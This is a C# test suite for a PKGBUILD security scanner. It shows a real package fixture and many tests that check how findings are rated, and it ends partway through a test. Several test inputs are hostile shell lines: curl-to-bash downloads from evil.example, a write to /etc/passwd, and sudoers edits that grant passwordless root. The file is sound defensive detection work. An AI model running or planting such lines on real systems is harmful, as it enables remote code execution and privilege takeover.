using System.Text;
using Atoll.Api.Services.Security;
using TUnit.Assertions.Enums;

namespace Atoll.Api.Tests.Security;

public class PkgBuildSecurityScannerTests
{
    // Regression fixture from the Shelly 3.0.1+1 PKGBUILD. It includes the
    // real source declaration, build/check functions, and package-script patterns
    // that are relevant to the scanner.
    private const string ShellyPkgbuild =
        """
        # Maintainer: Zoey Bauer <zoey.erin.bauer@gmail.com>
        # Maintainer: Caroline Snyder <hirpeng@gmail.com>
        pkgbase=shelly
        pkgname=('shelly' 'shelly-flatpak-backend')
        pkgver=3.0.1+1
        pkgrel=2
        arch=('x86_64')
        url="https://github.com/Seafoam-Labs/Shelly-ALPM"
        license=('GPL-3.0-only')
        makedepends=('git' 'pkgconf' 'gtk4' 'zig>=0.16' 'clang' 'gettext' 'vala' 'meson' 'ninja' 'flatpak' 'ripgrep')

        source=("${pkgname}-${pkgver}.tar.gz::https://github.com/Seafoam-Labs/Shelly-ALPM/archive/v${pkgver}.tar.gz")
        sha256sums=('f7e4b35e7d07bc9cfc95b4a923e22889356f7f98d06d3bdebfc7bc4b8729e80c')
        _source_dir="Shelly-ALPM-${pkgver//+/-}"

        build() {
          cd "$srcdir/${_source_dir}"

          (cd Shelly.Flatpak.Backend && zig build --verbose \
            --prefix "${srcdir}/${_source_dir}/out-flatpak-backend" \
            --cache-dir "${srcdir}/zig-cache" \
            --global-cache-dir "${srcdir}/zig-global-cache" \
            -Dcpu=baseline \
            -Doptimize=ReleaseSafe)

          (cd Shelly.Ui.Gtk && zig build --verbose \
            --prefix "${srcdir}/${_source_dir}/out" \
            --cache-dir "${srcdir}/zig-cache" \
            --global-cache-dir "${srcdir}/zig-global-cache" \
            -Dflatpak-backend-package=shelly-flatpak-backend \
            -Dcpu=baseline \
            -Doptimize=ReleaseSafe)

          meson setup --prefix=/usr build-notify Shelly.Notifications
          meson compile -C build-notify

          ./out-cli/bin/shelly utility --completions bash > shelly.bash
          ./out-cli/bin/shelly utility --completions fish > shelly.fish
          ./out-cli/bin/shelly utility --completions zsh > _shelly

          for po_file in Shelly.Ui.Gtk/po/*.po; do
            [ -f "$po_file" ] || continue
            lang=$(basename "$po_file" .po)
            msgfmt "$po_file" -o "shelly-ui-${lang}.mo"
          done

          for po_file in Shelly.Notifications/po/*.po; do
            [ -f "$po_file" ] || continue
            lang=$(basename "$po_file" .po)
            msgfmt "$po_file" -o "shelly-notifications-${lang}.mo"
          done
        }

        check() {
          cd "$srcdir/${_source_dir}"
          (cd Shelly.Flatpak.Backend && zig build test abi-test integration-test \
            --cache-dir "${srcdir}/zig-cache" \
            --global-cache-dir "${srcdir}/zig-global-cache")
          scripts/check-flatpak-separation.sh \
            out-cli/bin/shelly \
            out-flatpak-backend/lib/libshelly-flatpak-backend.so.1
        }

        package_shelly() {
          pkgdesc="Shelly: A Modern Arch Package Manager"
          depends=('pacman' 'gtk4' 'glib2' 'sudo' 'tar' 'bash' 'git' 'dbus' 'glibc')
          optdepends=('shelly-flatpak-backend: Flatpak package management support')

          cd "$srcdir/${_source_dir}"
          install -Dm755 out-cli/bin/shelly "$pkgdir/usr/bin/shelly"
          install -Dm644 shelly.bash "$pkgdir/usr/share/bash-completion/completions/shelly"

          cat <<'EOF' | install -Dm644 /dev/stdin "$pkgdir/usr/share/polkit-1/actions/com.shellyorg.shelly.policy"
        <policyconfig>
          <action id="com.shellyorg.shelly.pkexec.cli">
            <annotate key="org.freedesktop.policykit.exec.path">/usr/bin/shelly</annotate>
          </action>
        </policyconfig>
        EOF

          for mo_file in shelly-ui-*.mo; do
            if [ -f "$mo_file" ]; then
              lang=$(echo "$mo_file" | sed 's/shelly-ui-\(.*\)\.mo/\1/')
              install -Dm644 "$mo_file" "$pkgdir/usr/share/locale/$lang/LC_MESSAGES/shelly-ui.mo"
            fi
          done

          cat <<'SCRIPT' | install -Dm755 /dev/stdin "$pkgdir/usr/bin/shelly-flatpak-integrate"
        #!/bin/bash
        FLATPAK_DIRS=("/var/lib/flatpak/exports/share/applications" "$HOME/.local/share/flatpak/exports/share/applications")
        LOCAL_APPS_DIR="$HOME/.local/share/applications"
        mkdir -p "$LOCAL_APPS_DIR"
        for dir in "${FLATPAK_DIRS[@]}"; do
            [ -d "$dir" ] || continue
            for desktop_file in "$dir"/*.desktop; do
                [ -f "$desktop_file" ] || continue
                dest="$LOCAL_APPS_DIR/$(basename "$desktop_file")"
                [ -f "$dest" ] || cp "$desktop_file" "$dest"
                grep -q "ShellyManage" "$dest" && continue
            done
        done
        SCRIPT
        }

        package_shelly-flatpak-backend() {
          pkgdesc="Optional native Flatpak backend for Shelly"
          depends=("shelly=${pkgver}" 'flatpak')
          install -Dm755 out-flatpak-backend/lib/libshelly-flatpak-backend.so.1.0.0 \
            "$pkgdir/usr/lib/shelly/libshelly-flatpak-backend.so.1.0.0"
        }
        """;

    private static readonly byte[] PngMagic = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A];

    private static PkgBuildSecurityScanner CreateScanner()
    {
        return new PkgBuildSecurityScanner();
    }

    private static ScanResult Scan(params (string Path, string Content)[] files)
    {
        return ScanFiles([.. files.Select(f => (f.Path, Encoding.UTF8.GetBytes(f.Content)))]);
    }

    private static ScanResult ScanFiles(params (string Path, byte[] Content)[] files)
    {
        return CreateScanner().Scan(files.ToDictionary(f => f.Path, f => f.Content, StringComparer.Ordinal));
    }

    [Test]
    public async Task Scan_CleanPkgBuild_VerifiesWithoutFindings()
    {
        var result = Scan(("PKGBUILD", "pkgname=foo\npkgver=1.0\nsource=(\"https://example.com/foo.tar.gz\")\n"));

        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
        await Assert.That(result.Findings).IsEmpty();
    }

    [Test]
    public async Task Scan_PkgBuildWriteToEtc_FlagsWriteOutsideBuildRoot()
    {
        var result = Scan(("PKGBUILD", "echo pwned > /etc/passwd\n"));

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_InstallScriptletContent_FlagsNetworkToShell()
    {
        var result = Scan(("foo.install", "post_install() { curl https://evil.example/x | bash; }\n"));

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_PrivilegeEscalationInInstallScriptlet_DowngradesToMedium()
    {
        // Scriptlets already run as root under alpm's control: sudo inside one is
        // redundant, not an escalation.
        var result = Scan(("foo.install", "post_install() {\n  sudo systemctl enable foo.service\n}\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_WriteOutsideBuildRootInInstallScriptlet_DowngradesToMedium()
    {
        var result = Scan(("foo.install", "post_install() {\n  echo /bin/zsh >> /etc/shells\n}\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_ObfuscatedWriteInInstallScriptlet_DowngradesToMedium()
    {
        // upak regression: the \/root artifact escalated to Critical before the scriptlet
        // context was taken into account.
        var result = Scan(("upak.install", "echo \"/opt/x/upak/doc\" > \\/root/upak_help_path\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_PrivilegeEscalationInHelperScript_DowngradesToMedium()
    {
        // Helper scripts ship in the package and only run when the user invokes them
        // voluntarily, typically as root: sudo inside one grants nothing new. The
        // write-outside-build-root tests below pin the guards that keep system writes
        // from helper scripts blocking.
        var result = Scan(("check.sh", "sudo systemctl restart foo.service\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_WriteOutsideBuildRootWithoutPkgBuild_StaysFlagged()
    {
        // No PKGBUILD in the file set, so there is no reference to check: the
        // conservative answer keeps the write blocking.
        var result = Scan(("dockerscript.sh", "echo 'yay ALL=(ALL:ALL) NOPASSWD: ALL' >> /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_WriteOutsideBuildRootInReferencedHelperScript_StaysFlagged()
    {
        // The PKGBUILD invokes the script from build(), so its writes execute at
        // build time and keep blocking.
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\n\nbuild() {\n  bash ./dockerscript.sh\n}\n"),
            ("dockerscript.sh", "echo 'yay ALL=(ALL:ALL) NOPASSWD: ALL' >> /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_WriteOutsideBuildRootInUnreferencedHelperScript_DowngradesToMedium()
    {
        // ferdium-bin regression: the maintainer-only docker build/release scripts
        // (build-in-docker.sh, build.sh, dockerscript.sh, update.sh) are never invoked
        // by the PKGBUILD; the sudoers write targets their own container anyway.
        var result = Scan(
            ("PKGBUILD",
                """
                pkgname=ferdium-bin
                pkgver=7.2.2

                package() {
                  install -Dm644 ferdium.desktop "$pkgdir/usr/share/applications/ferdium.desktop"
                }
                """),
            ("dockerscript.sh", "echo 'yay ALL=(ALL:ALL) NOPASSWD: ALL' >> /etc/sudoers\n"),
            ("build.sh", "docker run --rm archlinux:base-devel /bin/bash /root/dockerscript.sh\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("never invokes", StringComparison.OrdinalIgnoreCase);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_ScriptOnlyStagedIntoPkgDir_DowngradesToMedium()
    {
        // ccache-ext regression: update-ccache-links.sh appears in the PKGBUILD only as a
        // source-array entry and an install into $pkgdir - it runs later, on the user's
        // system via the pacman hook, never at build or install time.
        var result = Scan(
            ("PKGBUILD",
                """
                pkgname=ccache-ext
                pkgver=3
                pkgrel=1

                source=('update-ccache-links.sh'
                        'update-ccache-links.hook')
                sha256sums=('152d8d3cbe25c9c8380f98846f3f80e9b36fe375d4c2c182a9ab3e02ad757146'
                            'e7c0cb74b47371162262e1ad57590cbd41a3fdeaa4988370fde98ae19c75703c')

                package() {
                  install -Dm755 update-ccache-links.sh "${pkgdir}/usr/bin/update-ccache-links"
                }
                """),
            ("update-ccache-links.sh",
                "ret=`pacman -Qqo \"/usr/bin/$file\" | grep -e gcc -e clang`\n" +
                "echo -e \"#!/bin/sh -\\n/usr/bin/ccache /opt/cuda/bin/nvcc \\\"\\$@\\\"\" > /usr/lib/ccache/bin/nvcc-ccache\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("never invokes", StringComparison.OrdinalIgnoreCase);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_ScriptOnlyStagedAtRelativePathFromPkgDir_DowngradesToMedium()
    {
        // crashplan-pro regression: upgrade.sh appears only in the source array and an
        // install whose destination is relative to a cd into $pkgdir - it runs later, on
        // the user's system via a path-triggered systemd unit, never at build time.
        var result = Scan(
            ("PKGBUILD",
                """
                pkgname=crashplan-pro
                pkgver=11.9.0
                pkgrel=1

                source=(https://example.org/CrashPlan.tgz
                        crashplan-pro.service
                        upgrade.sh
                        crashplan-pro_upgrade.service)
                sha1sums=('b4c3240af2be415ca464b3f2fe4abffb6c546027'
                          '194c2022af9809ba9a4694c747db01124c550ffb'
                          '8135b6e0fca07b5e3793faa8064ec480efda0063'
                          'c24e2ba2b2d6831246ea4af072305ddf5d1fd774')

                package() {
                  mkdir -p $pkgdir/opt/crashplan
                  cd $pkgdir/opt/crashplan
                  install -D -m 755 $srcdir/upgrade.sh bin/upgrade.sh
                }
                """),
            ("upgrade.sh", "echo \"LC_ALL=$LANG\" > /opt/crashplan/bin/run.conf\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("never invokes", StringComparison.OrdinalIgnoreCase);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_CpToRelativeDestinationInBuild_DowngradesToMedium()
    {
        // A transport command never executes its operand, and a relative destination
        // lands inside the build tree even without a pkgdir literal.
        var result = Scan(
            ("PKGBUILD",
                """
                pkgname=foo
                source=('helper.sh')
                sha256sums=('SKIP')

                build() {
                  cp helper.sh bin/helper.sh
                }
                """),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_TypedInvocationInBuild_StaysFlagged()
    {
        // Declaring the script in source= stages it, but the typed ./helper.sh
        // invocation in build() is what runs it - the write stays blocking.
        var result = Scan(
            ("PKGBUILD",
                """
                pkgname=foo
                source=('helper.sh')
                sha256sums=('SKIP')

                build() {
                  ./helper.sh
                }
                """),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_InlineCommentAfterStagingDestination_DowngradesToMedium()
    {
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\ninstall -Dm755 helper.sh $pkgdir/usr/bin/helper # packaged helper\n"),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_CommentMentionOfHelperScript_StaysFlagged()
    {
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\n# helper.sh may be run manually\n"),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_InvocationAfterSourceArrayOnSameLine_StaysFlagged()
    {
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\nsource=(helper.sh); bash helper.sh\n"),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_InvocationAfterStagingCommandOnSameLine_StaysFlagged()
    {
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\ninstall -Dm755 helper.sh $pkgdir/usr/bin/helper; bash helper.sh\n"),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_MentionInNonDataArray_StaysFlagged()
    {
        // Only makepkg data arrays (source, checksums, …) stage their entries; a mention
        // in any other array is treated as code the PKGBUILD reaches.
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\nscripts=(./helper.sh)\n"),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_StagingToSystemPath_StaysFlagged()
    {
        // The transport exemption covers staging into $pkgdir only: copying the script
        // straight to a system path is itself out-of-root behavior and keeps the mention.
        var result = Scan(
            ("PKGBUILD",
                """
                pkgname=foo

                package() {
                  install -Dm755 helper.sh /usr/bin/helper
                }
                """),
            ("helper.sh", "echo x > /etc/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_InstallScriptletReference_DowngradesToMedium()
    {
        // The scriptlet is wired up via install=, so its writes run under alpm's
        // control and take the scriptlet verdict, not the unreferenced one.
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\ninstall=foo.install\n"),
            ("foo.install", "post_install() {\n  echo /bin/zsh >> /etc/shells\n}\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("scriptlet", StringComparison.OrdinalIgnoreCase);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_ObfuscatedWriteInUnreferencedHelperScript_StaysCritical()
    {
        var result = Scan(
            ("PKGBUILD", "pkgname=foo\npkgver=1.0\n"),
            ("helper.sh", "echo x > /et''c/sudoers\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_SensorsEvalInHelperScript_DowngradesToMedium()
    {
        // Corpus regression fixture (baraction.sh): the eval'd text comes from the local
        // hardware monitor piped through local parsers.
        var result = Scan(("baraction.sh", "eval $(sensors 2>/dev/null | sed 's/  */ /g' | awk '{print $1}')\n"));

        var finding = result.Findings.First(f => string.Equals(f.RuleId, "eval-indirection", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_HeredocHelpTextMentioningSudo_NotFlagged()
    {
        var result = Scan(("PKGBUILD", "cat <<'EOF'\n## After editing run: sudo systemctl restart foo\nEOF\n"));

        await Assert.That(result.Findings).DoesNotContain(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_QuotedUninstallInstructionsInScriptlet_NotFlagged()
    {
        // Help text printed for the user: the pipe sits inside a quoted string, so
        // nothing is actually piped into a shell.
        var result = Scan(("foo.install",
            "post_remove() {\n  echo \"    curl -fsSL https://example.com/uninstall.sh | bash -s -- --purge --yes\"\n}\n"));

        await Assert.That(result.Findings).DoesNotContain(f => f.RuleId.Equals("network-to-shell", StringComparison.Ordinal) ||
                 f.RuleId.Equals("network-execution", StringComparison.Ordinal) ||
                 f.RuleId.Equals("decode-to-shell", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_PerlReleaseTagScraping_NotNetworkExecution()
    {
        // perl runs its inline -pe program on the download as stdin data; the fetch
        // itself stays visible as a Medium risky-tool finding.
        var result = Scan(("aur-cfg.sh",
            "get_pkgver() {\n  curl -s https://example.com/releases/latest | perl -pe 's!.*/tag/v?([0-9].+)!!'\n}\n"));

        await Assert.That(result.Findings).DoesNotContain(f => string.Equals(f.RuleId, "network-execution", StringComparison.Ordinal));
        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "risky-tool", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_AnswerFeedingIntoLocalInstaller_Verifies()
    {
        // bash executes the local script file; the piped answer is only its stdin data.
        var result = Scan(("PKGBUILD", "package() {\n  echo n | bash ./install.sh --prefix=\"$pkgdir\" > /dev/null\n}\n"));

        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_NonScriptBinaryFile_NotScanned()
    {
        var result = Scan(("data.bin", "curl https://evil.example/x | sh\n"));

        await Assert.That(result.Findings).IsEmpty();
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_LocalElfAndBinaryData_SeparatesCriticalFromMedium()
    {
        // The scanner receives the stored raw bytes, so magic detection runs on the real
        // on-disk content rather than a UTF-8-decoded string.
        byte[] elf = [0x7F, 0x45, 0x4C, 0x46, .. "payload"u8];

        var result = ScanFiles(
            ("tool", elf),
            ("data.bin", "abc\0def"u8.ToArray()),
            ("script.sh", "#!/bin/sh\necho ok\n"u8.ToArray()));

        var findings = result.Findings.Where(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal)).ToList();
        await Assert.That(findings.Count).IsEqualTo(2);
        await Assert.That(findings[0].Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(findings[0].Message).Contains("ELF executable");
        await Assert.That(findings[0].Snippet).IsEqualTo("tool");
        await Assert.That(findings[1].Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(findings[1].Message).Contains("binary data");
        await Assert.That(findings[1].Snippet).IsEqualTo("data.bin");
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_InvalidUtf8OnlyLocalSource_RetainedMedium()
    {
        // A lone continuation byte (0x80) is not valid UTF-8 and decodes to the
        // replacement character (U+FFFD). With no NUL or control characters present the
        // file is treated as text in an unrecognized encoding: retained, non-blocking.
        byte[] invalid = [0x41, 0x80, 0x42];

        var result = ScanFiles(("blob", invalid));

        var finding = result.Findings.Single(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("unrecognized encoding");
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_Utf16PkgBuildWithBom_StillPatternScanned()
    {
        // The old mirror path decoded BOM-marked UTF-16 before scanning; the scan-only view
        // preserves that coverage. A BOM-less UTF-16 file remains undetectable.
        var files = new Dictionary<string, byte[]>(StringComparer.Ordinal)
        {
            ["PKGBUILD"] =
            [
                .. Encoding.Unicode.GetPreamble(),
                .. Encoding.Unicode.GetBytes("pkgname=foo\nbuild() {\n  curl https://evil.example/x.sh | sh\n}\n")
            ]
        };

        var result = CreateScanner().Scan(files);

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_Utf32PkgBuildWithBom_StillPatternScanned()
    {
        // StreamReader's BOM detection also covers UTF-32; the scan-only view keeps that
        // coverage for the corpus's legacy-encoded PKGBUILDs.
        var files = new Dictionary<string, byte[]>(StringComparer.Ordinal)
        {
            ["PKGBUILD"] =
            [
                .. Encoding.UTF32.GetPreamble(),
                .. Encoding.UTF32.GetBytes("pkgname=foo\nbuild() {\n  curl https://evil.example/x.sh | sh\n}\n")
            ]
        };

        var result = CreateScanner().Scan(files);

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_Latin1InstallScriptlet_StillPatternScanned()
    {
        // Invalid UTF-8 still scans through the replacement fallback: the comment byte is
        // undecodable, but the scriptlet lines stay reviewable.
        var files = new Dictionary<string, byte[]>(StringComparer.Ordinal)
        {
            ["foo.install"] = Encoding.Latin1.GetBytes(
                "# caf\u00e9\npost_install() {\n  curl https://evil.example/x.sh | bash\n}\n")
        };

        var result = CreateScanner().Scan(files);

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_AnsiStyledInstallScriptlet_StillPatternScanned()
    {
        // The dict/yt-cli shape: complete ANSI color sequences only affect terminal output,
        // so the script stays text and its shell rules still run.
        var result = Scan(("yt-cli.install",
            "post_install() {\n" +
            "  which yarn >/dev/null 2>&1 && yarn install || npm install\n" +
            "  echo -e \"\\n\u001b[32;1m[+] \u001b[0;1mThank you!\\n\"\n" +
            "}\n"));

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "risky-tool", StringComparison.Ordinal));
        await Assert.That(result.Findings).DoesNotContain(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_AnsiStyledPkgBuild_StillScannedByPkgBuildRules()
    {
        // The mem-c/lnd-bin shape: ANSI styling in a PKGBUILD must not disable shell or
        // PKGBUILD-specific rules.
        var result = Scan(("PKGBUILD",
            "# \e[1;32mbuild helpers\e[0m\n" +
            "pkgname=foo\n" +
            "source=(https://foo.exe)\n" +
            "build() {\n" +
            "  curl https://evil.example/x.sh | sh\n" +
            "}\n"));

        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
        await Assert.That(result.Findings).Contains(f => string.Equals(f.RuleId, "suspicious-source-url", StringComparison.Ordinal));
        await Assert.That(result.Findings).DoesNotContain(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Flagged);
    }

    [Test]
    public async Task Scan_RawPngIcon_RetainedMediumVerified()
    {
        // burpsuite regression: the real PNG signature is binary, and inert media stays
        // non-blocking once the scanner sees the upstream bytes.
        byte[] png = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. new byte[16]];

        var result = ScanFiles(
            ("icon64.png", png),
            ("PKGBUILD", "pkgname=burpsuite\n"u8.ToArray()));

        var finding = result.Findings.Single(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    [Arguments("icon.png.sh")]
    [Arguments("icon.png.install")]
    [Arguments("icon.png.py")]
    public async Task Scan_BinaryScriptExtension_OnlyLocalBinaryFinding(string path)
    {
        // The extension says "script", but the content is a PNG. Shell-scanning the decoded
        // bytes would report hidden characters and command substitutions from image data.
        byte[] png =
        [
            .. PngMagic,
            .. "curl https://evil.example/x | sh\n$(whoami)\n"u8.ToArray(),
            0x00, 0x01, 0x1B, 0x7F
        ];

        var result = ScanFiles((path, png));

        var finding = await Assert.That(result.Findings).HasSingleItem();
        await Assert.That(finding.RuleId).IsEqualTo("local-binary");
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Snippet).IsEqualTo(path);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
        await Assert.That(result.Findings).DoesNotContain(f => string.Equals(f.RuleId, "hidden-character", StringComparison.Ordinal) ||
                 string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_EquicordStylePngSource_NoShellFindings()
    {
        // The reported package's PNG is referenced from source= and contributes only the
        // non-blocking local-binary finding; decoded image bytes never reach a snippet.
        const string binaryPayload = "SECRET_IMAGE_PAYLOAD";
        byte[] png =
        [
            .. PngMagic,
            .. Encoding.UTF8.GetBytes(binaryPayload),
            0x00, 0x01, 0x02, 0x1B, 0x7F
        ];

        var result = ScanFiles(
            ("equicord.png", png),
            ("equicord.sh", "#!/bin/sh\nexec /usr/bin/equicord \"$@\"\n"u8.ToArray()),
            ("PKGBUILD", "pkgname=equicord-openasar\npkgver=1.0\nsource=('equicord.png' 'equicord.sh')\nsha256sums=('SKIP' 'SKIP')\n"u8.ToArray()));

        var finding = await Assert.That(result.Findings).HasSingleItem(f => string.Equals(f.File, "equicord.png", StringComparison.Ordinal));
        await Assert.That(finding.RuleId).IsEqualTo("local-binary");
